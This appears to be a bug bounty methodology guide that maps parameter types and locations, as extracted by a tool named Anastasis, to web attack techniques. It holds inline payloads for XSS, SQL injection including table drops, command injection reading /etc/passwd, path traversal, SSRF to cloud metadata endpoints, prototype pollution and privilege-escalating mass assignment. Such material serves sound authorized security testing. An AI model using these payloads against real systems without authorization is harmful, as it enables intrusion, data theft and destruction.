# Parameter Fuzzing Guide

Turning Anastasis parameter extraction output into concrete attack strategies for bug bounty.

---

## Anastasis Parameter Format

Anastasis extracts parameters in this structure:
```json
{
  "name": "email",
  "type": "email",          // string, number, boolean, email, uuid, url, timestamp, array, object, unknown
  "required": true,
  "confidence": 0.95,
  "location": "body",       // body, query, path, header, cookie
  "constraints": {
    "format": "email",
    "minLength": 5,
    "maxLength": 255,
    "pattern": "regex",
    "enum": ["val1", "val2"],
    "min": 0,
    "max": 100
  },
  "example": "user@example.com"
}
```

---

## Type-Specific Attack Strategies

### Type: `email`
**Params**: email, userEmail, contactEmail, notificationEmail
**Attacks**:
- **Account enumeration**: Register/login with known emails, observe different responses for existing vs non-existing
- **Account takeover**: Test password reset with victim's email
- **Email header injection**: `user@example.com%0aCc:attacker@evil.com`
- **Domain bypass**: If validation checks domain, try `user@allowed.com.evil.com` or `user@evil.com\n@allowed.com`
- **Long email**: exceed maxLength boundary if constraint exists
- **Special characters**: `"user"@example.com`, `user+tag@example.com` (tag may bypass duplicate checks)
- **Case sensitivity**: `User@Example.Com` vs `user@example.com` (different accounts for same user?)

### Type: `url`
**Params**: url, webhookUrl, callbackUrl, imageUrl, redirectUrl, returnUrl, avatarUrl, feedUrl
**Attacks**:
- **SSRF**: `http://127.0.0.1`, `http://169.254.169.254` (AWS metadata), `http://[::1]`, `http://0x7f000001`
- **SSRF bypass**: `http://127.0.0.1.nip.io`, `http://127.1`, `http://2130706433` (decimal IP)
- **Protocol smuggling**: `gopher://`, `file:///etc/passwd`, `dict://`, `ftp://`
- **Open redirect**: If used in redirects, test `//evil.com`, `https://evil.com`, `/\evil.com`
- **DNS rebinding**: Serve a domain that alternates between allowed IP and internal IP

### Type: `string` (general)
**Params**: name, description, title, comment, message, query, search, content, bio, address
**Attacks**:
- **XSS**: `<script>alert(1)</script>`, `"><img src=x onerror=alert(1)>`, `javascript:alert(1)`
- **SQL injection**: `' OR '1'='1`, `1; DROP TABLE users--`, `" OR ""="`, `1' AND SLEEP(5)--`
- **Template injection**: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`
- **Command injection**: `; ls`, `| cat /etc/passwd`, `` `id` ``, `$(whoami)`
- **Path traversal**: `../../../etc/passwd`, `..%2f..%2f..%2fetc/passwd`
- **Boundary testing**: If minLength/maxLength constraints exist, test at boundaries (min-1, max+1)
- **Unicode**: null bytes `%00`, Unicode normalization bypass, homoglyph attacks
- **LDAP injection**: `*)(uid=*))(|(uid=*`, `)(cn=))\x00`

### Type: `number`
**Params**: id, amount, price, quantity, page, limit, offset, count, size, age, rating
**Attacks**:
- **IDOR**: If this is a resource ID, increment/decrement to access other resources
- **Integer overflow**: `2147483647` (INT_MAX), `9999999999999999`
- **Negative values**: `-1`, `-100` (negative price = credit? negative quantity = refund?)
- **Zero**: `0` often causes division errors or bypasses checks
- **Float where int expected**: `1.5`, `0.1` — may cause rounding errors in financial calculations
- **Boundary testing**: If min/max constraints, test min-1 and max+1
- **Type juggling**: `"1"`, `true`, `[1]` — does the API coerce types?
- **Scientific notation**: `1e10`, `1e308` (infinity), `NaN`

### Type: `boolean`
**Params**: isAdmin, isVerified, enabled, active, premium, approved, confirmed, isPublic, canEdit, hasAccess
**Attacks**:
- **Privilege escalation**: Set `isAdmin: true`, `role: "admin"`, `verified: true` in request body
- **Feature flag bypass**: `premium: true`, `betaFeature: true`
- **Approval bypass**: `approved: true`, `confirmed: true` on creation/update endpoints
- **Type confusion**: Try `1`, `"true"`, `"yes"`, `[]`, `null` — different truthy evaluations
- **Mass assignment**: Even if the UI doesn't expose these fields, send them in the API request

### Type: `uuid`
**Params**: id, userId, orderId, sessionId, token, reference
**Attacks**:
- **IDOR**: Even UUIDs can be predicted if v1 (timestamp-based) — check UUID version
- **UUID v1 analysis**: Extract timestamp and MAC address from v1 UUIDs
- **Null UUID**: `00000000-0000-0000-0000-000000000000` — may be a default/system account
- **Invalid format**: Omit dashes, wrong length — test input validation
- **SQL injection via UUID**: `' OR '1'='1` in UUID field if not properly parameterized

### Type: `timestamp` / `datetime`
**Params**: date, createdAt, expiresAt, startDate, endDate, timestamp, scheduledAt
**Attacks**:
- **Time-based bypass**: Set `expiresAt` to far future, bypass time-limited features
- **Past date manipulation**: Set date to before a policy/rule was enacted
- **Timezone confusion**: Same time in different timezones may bypass time-window checks
- **Invalid dates**: `9999-12-31`, `0000-01-01`, negative timestamps
- **Race condition**: Submit two requests with overlapping time windows

### Type: `array`
**Params**: ids, tags, items, roles, permissions, files, emails
**Attacks**:
- **Batch IDOR**: `[1, 2, 3, 4, 5]` — access multiple resources in one request
- **Empty array**: `[]` — may bypass "at least one required" checks
- **Oversized array**: `[1,2,...,10000]` — DoS via large payload processing
- **Mixed types**: `[1, "admin", true, null]` — type confusion in array processing
- **Nested arrays**: `[[1,2],[3,4]]` — unexpected depth may cause errors

### Type: `object`
**Params**: profile, settings, config, metadata, options, filters, data
**Attacks**:
- **Prototype pollution**: `{"__proto__": {"isAdmin": true}}`, `{"constructor": {"prototype": {"isAdmin": true}}}`
- **Mass assignment**: Add fields that shouldn't be user-controllable
- **Nested injection**: Deep nesting to bypass flat validation `{"a": {"b": {"c": "payload"}}}`
- **Extra fields**: Add fields beyond what the API documents — look at what gets stored

---

## Location-Specific Strategies

### Path Parameters (`location: "path"`)
Almost always IDOR candidates. For every path parameter:
1. Note the current value from the example
2. Try other valid-looking values (increment/decrement IDs, other UUIDs)
3. Try the authenticated user's own ID vs other users' IDs
4. Try special values: `0`, `-1`, `null`, `undefined`, `admin`, `*`

### Query Parameters (`location: "query"`)
- **Parameter pollution**: `?id=1&id=2` — which one wins? Different frameworks handle differently
- **Hidden params**: Try adding common params not in the spec: `?debug=true`, `?admin=1`, `?verbose=1`, `?test=1`
- **Type override**: `?format=json` → `?format=xml` — different parsers may have different vulnerabilities
- **Sort/filter injection**: `?sort=name` → `?sort=name;DROP TABLE users--` (SQL injection in ORDER BY)

### Body Parameters (`location: "body"`)
- **Mass assignment**: Send ALL extracted body params even if the UI only uses some
- **Content-Type manipulation**: Change `application/json` to `application/xml` — parser differential attacks
- **JSON vs form encoding**: Same params in different content types may hit different validation
- **Extra fields**: Always try adding `role`, `isAdmin`, `permissions`, `type` even if not in spec

### Cookie Parameters (`location: "cookie"`)
- **Cookie injection**: Set additional cookies via XSS or header injection
- **Session manipulation**: Modify session cookie values
- **Cookie scope**: Can cookies from one subdomain affect another?
- **Overlong cookies**: Exceed server's cookie size limit to cause errors

### Header Parameters (`location: "header"`)
- **Host header injection**: Different `Host` values may route to different backends (cache poisoning, password reset poisoning)
- **X-Forwarded-For spoofing**: Bypass IP-based restrictions
- **Content-Type manipulation**: Trigger different parsers
- **Custom header bypass**: If auth is in a custom header, what happens when it's missing?

---

## Constraint-Based Testing

When Anastasis extracts constraints, generate boundary test cases:

| Constraint | Test Cases |
|-----------|-----------|
| `minLength: 8` | Test with 7 chars, 0 chars, exactly 8 |
| `maxLength: 100` | Test with 101 chars, 10000 chars |
| `min: 0` | Test with -1, -999999 |
| `max: 100` | Test with 101, MAX_INT |
| `enum: ["a","b","c"]` | Test with "d", "", null, number |
| `format: "email"` | Test with invalid email, special chars |
| `pattern: "^[a-z]+$"` | Test with uppercase, special chars, unicode |
| `required: true` | Omit the field, send null, send empty string |

---

## Mass Assignment Detection

When Anastasis discovers endpoints with many body params, check for mass assignment:

1. List all params discovered for a resource's CREATE (POST) endpoint
2. List all params discovered for the same resource's UPDATE (PUT/PATCH) endpoint
3. Compare with what the UI actually sends (fewer fields)
4. The difference = potential mass assignment fields
5. Specifically look for: `role`, `isAdmin`, `verified`, `approved`, `plan`, `credits`, `balance`, `permissions`, `type`, `status`, `active`

---

## Generating Wordlists from Parameters

Anastasis parameter names make excellent custom wordlists:
- Extract all unique param names → custom parameter fuzzing wordlist
- Extract all unique path segments → custom endpoint brute-force wordlist
- Extract all unique header names → custom header fuzzing wordlist
- Combine with Anastasis endpoint paths → targeted content discovery
